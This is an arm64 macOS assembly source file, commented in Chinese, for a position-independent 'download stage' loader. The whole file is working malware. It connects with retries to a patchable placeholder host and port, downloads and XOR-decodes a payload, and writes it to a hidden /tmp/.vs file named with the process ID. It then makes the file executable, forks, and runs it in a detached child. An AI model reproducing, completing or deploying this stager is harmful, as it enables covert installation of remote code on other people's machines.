// darwin arm64 纯 PIC 下载 Stage（clang --target=arm64-apple-darwin -x assembler-with-cpp）
// 直接 macOS BSD syscall（x16 = 0x2000000+N，svc #0x80），全用 adr 局部寻址，nreloc=0 纯位置无关。
// darwin arm64 固定 token "m64   "、a 参数 code "m64"。
// 寄存器：x19=fd, x20=payload_buf, x21=len, x22=port_int, x23=path_ptr, x24=retry_left, x25/x26 临时

#ifndef EXTRA_PAD
.set EXTRA_PAD, 0
#endif

.macro SC sysno
    movz x16, #\sysno
    movk x16, #0x200, lsl #16
    svc #0x80
.endm

.macro APPEND_STR lbl
    adr x10, \lbl
    99:
    ldrb w11, [x10], #1
    cbz w11, 98f
    strb w11, [x25], #1
    b 99b
98:
.endm

.macro APPEND_HOST
    adr x10, host_ph
    mov x11, #32
    97:
    ldrb w12, [x10], #1
    cbz w12, 96f
    strb w12, [x25], #1
    subs x11, x11, #1
    b.ne 97b
96:
.endm

.text
.align 4
.globl _start
_start:
    sub sp, sp, #2048

    adr x9, port_ph
    ldrb w10, [x9]
    lsl w22, w10, #8
    ldrb w10, [x9, #1]
    orr w22, w22, w10
    cbz w22, .Lfail

    mov x24, #30
.Lretry_loop:
    mov x0, #2
    mov x1, #1
    mov x2, #0
    SC 97                   // socket(AF_INET, SOCK_STREAM, 0)
    b.cs .Lsleep_retry
    mov x19, x0

    // sockaddr_in at sp+1024: len=16, family=2, port 2B raw BE, ip 4B BE
    add x9, sp, #1024
    movz w10, #0x0210
    strh w10, [x9]
    adr x11, port_ph
    ldrh w12, [x11]
    strh w12, [x9, #2]
    adr x1, host_ph
    add x2, x9, #4
    mov x3, #0

.Lparse_oct:
    mov x4, #0
    mov x5, #0
.Lparse_dig:
    ldrb w6, [x1], #1
    cmp w6, #48
    b.lo .Lafter_dig
    cmp w6, #57
    b.hi .Lafter_dig
    mov w7, #10
    mul w8, w4, w7
    sub w6, w6, #48
    add w4, w8, w6
    cmp w4, #255
    b.hi .Lclose_sleep
    add x5, x5, #1
    b .Lparse_dig
.Lafter_dig:
    cbz x5, .Lclose_sleep
    strb w4, [x2], #1
    add x3, x3, #1
    cmp x3, #4
    b.eq .Lcheck_ip_end
    ldrb w6, [x1], #1
    cmp w6, #46
    b.ne .Lclose_sleep
    b .Lparse_oct
.Lcheck_ip_end:
    ldrb w6, [x1]
    cbnz w6, .Lclose_sleep

    mov x0, x19
    add x1, sp, #1024
    mov x2, #16
    SC 98                   // connect(fd, sockaddr*, 16)
    b.cs .Lclose_sleep

#ifdef WS
    mov x25, sp
    APPEND_STR s_get
    APPEND_STR code_str
    APPEND_STR s_andh
    APPEND_HOST
    // 追加十进制端口：低位先写入 sp+1536 再逆序拷贝到请求中
    mov x13, x22
    mov x14, #0
    mov x15, #10
    add x18, sp, #1536
.Lpd_loop:
    udiv x16, x13, x15
    msub x17, x16, x15, x13
    add w17, w17, #48
    strb w17, [x18], #1
    add x14, x14, #1
    mov x13, x16
    cbnz x13, .Lpd_loop
.Lpd_rev:
    sub x18, x18, #1
    ldrb w17, [x18]
    strb w17, [x25], #1
    subs x14, x14, #1
    b.ne .Lpd_rev

    APPEND_STR s_http
    APPEND_HOST
    APPEND_STR s_endhdr

    mov x27, sp
    sub x27, x25, x27        // 请求长度
    mov x25, sp             // ptr
    mov x26, x27            // remaining
.Lwreq_loop:
    cbz x26, .Lreq_done
    mov x0, x19
    mov x1, x25
    mov x2, x26
    SC 4                    // write
    b.cs .Lclose_req_fail
    cmp x0, #0
    b.le .Lclose_req_fail
    add x25, x25, x0
    sub x26, x26, x0
    b .Lwreq_loop
#else
    adr x11, token6
    ldr x12, [x11]
    str x12, [sp]
    adr x11, port_ph
    ldrh w12, [x11]
    strh w12, [sp, #6]
    adr x11, host_ph
    ldp x12, x13, [x11]
    stp x12, x13, [sp, #8]
    ldp x12, x13, [x11, #16]
    stp x12, x13, [sp, #24]

    mov x25, sp
    mov x26, #40
.Lwreq_loop:
    cbz x26, .Lreq_done
    mov x0, x19
    mov x1, x25
    mov x2, x26
    SC 4
    b.cs .Lclose_req_fail
    cmp x0, #0
    b.le .Lclose_req_fail
    add x25, x25, x0
    sub x26, x26, x0
    b .Lwreq_loop
#endif

.Lreq_done:
    // mmap(NULL, 32MB, PROT=7, FLAGS=0x1002, fd=-1, off=0)
    mov x0, #0
    movz x1, #0x200, lsl #16
    mov x2, #7
    movz x3, #0x1002
    mov x4, #-1
    mov x5, #0
    SC 197
    b.cs .Lclose_req_fail
    mov x20, x0             // 缓冲基址
    mov x21, #0             // 已收偏移

.Lrecv_loop:
    mov x0, x19
    add x1, x20, x21
    movz x2, #0x10, lsl #16
    SC 3                    // read
    b.cs .Lrecv_done_close
    cmp x0, #0
    b.le .Lrecv_done_close
    add x21, x21, x0
    movz x9, #0x1f0, lsl #16
    cmp x21, x9
    b.lo .Lrecv_loop

.Lrecv_done_close:
    mov x0, x19
    SC 6                    // close socket

#ifdef WS
    cmp x21, #64
    b.lo .Lfail
    mov x9, #0
    sub x10, x21, #3
    movz w13, #0x0a0d
    movk w13, #0x0a0d, lsl #16
.Lfind_sep:
    cmp x9, x10
    b.hs .Lfail
    add x11, x20, x9
    ldr w12, [x11]
    cmp w12, w13
    b.eq .Lsep_found
    add x9, x9, #1
    b .Lfind_sep
.Lsep_found:
    add x20, x20, x9
    add x20, x20, #4
    sub x21, x21, x9
    sub x21, x21, #4
    cmp x21, #64
    b.lo .Lfail
#else
    cmp x21, #64
    b.lo .Lfail
#endif

    // 原地 XOR 0x99
    mov x9, #0
    mov w12, #0x99
.Lxor_loop:
    add x10, x20, x9
    ldrb w11, [x10]
    eor w11, w11, w12
    strb w11, [x10]
    add x9, x9, #1
    cmp x9, x21
    b.lo .Lxor_loop

    // 构造 /tmp/.vs + 8位 PID hex 于 sp+1024
    add x23, sp, #1024
    movz x9, #0x742f
    movk x9, #0x706d, lsl #16
    movk x9, #0x2e2f, lsl #32
    movk x9, #0x7376, lsl #48
    str x9, [x23]
    SC 20                   // getpid -> w0
    mov w13, w0
    adr x14, hex_digits
    add x18, sp, #1536
    mov x15, #8
.Lhex_fwd:
    and w16, w13, #0xf
    ldrb w17, [x14, x16]
    strb w17, [x18], #1
    lsr w13, w13, #4
    subs x15, x15, #1
    b.ne .Lhex_fwd
    add x15, x23, #8
.Lhex_rev:
    sub x18, x18, #1
    ldrb w17, [x18]
    strb w17, [x15], #1
    // 循环 8 次
    sub x9, x15, x23
    sub x9, x9, #8
    cmp x9, #8
    b.lo .Lhex_rev
    strb wzr, [x23, #16]

    mov x0, x23
    movz x1, #0x601
    mov x2, #448            // 0700
    SC 5                    // open
    b.cs .Lfail
    mov x19, x0             // 文件 fd

    // 写文件循环
    mov x25, x20
    mov x26, x21
.Lwf_loop:
    cbz x26, .Lwf_done
    mov x0, x19
    mov x1, x25
    mov x2, x26
    SC 4
    b.cs .Lclose_file_fail
    cmp x0, #0
    b.le .Lclose_file_fail
    add x25, x25, x0
    sub x26, x26, x0
    b .Lwf_loop
.Lwf_done:
    mov x0, x19
    SC 6                    // close

    mov x0, x23
    mov x1, #448
    SC 15                   // chmod(path, 0700)
    b.cs .Lfail

    str x23, [sp, #1088]
    str xzr, [sp, #1096]
    str xzr, [sp, #1104]

    SC 2                    // fork
    b.cs .Lfail
    cbz x0, .Lchild_exec

    // 父进程立即 exit(0)
    mov x0, #0
    SC 1
    b .Lfail

.Lchild_exec:
    mov x0, x23
    add x1, sp, #1088
    add x2, sp, #1104
    SC 59                   // execve(path, argv, envp)
    b .Lfail

.Lclose_file_fail:
    mov x0, x19
    SC 6
    b .Lfail
.Lclose_req_fail:
    mov x0, x19
    SC 6
    b .Lfail
.Lclose_sleep:
    mov x0, x19
    SC 6
.Lsleep_retry:
    mov x0, #1
    SC 35                   // sleep(1)
    subs x24, x24, #1
    b.ne .Lretry_loop

.Lfail:
    mov x0, #1
    SC 1                    // exit(1)
    b .Lfail

.align 3
token6:     .ascii "m64   "
host_ph:    .byte 1,1,1,1, 9,9,9,9, 3,3,3,3, 4,4,4,4, 5,5,5,5, 6,6,6,6, 7,7,7,7, 8,8,8,8
port_ph:    .byte 0xd9, 0x03
code_str:   .asciz "m64"
s_get:      .asciz "GET /?a="
s_andh:     .asciz "&h="
s_twsp:     .asciz "&t=ws_&p="
s_http:     .asciz " HTTP/1.1\r\nHost: "
s_endhdr:   .asciz "\r\nConnection: close\r\n\r\n"
hex_digits: .ascii "0123456789abcdef"
.fill EXTRA_PAD, 1, 0
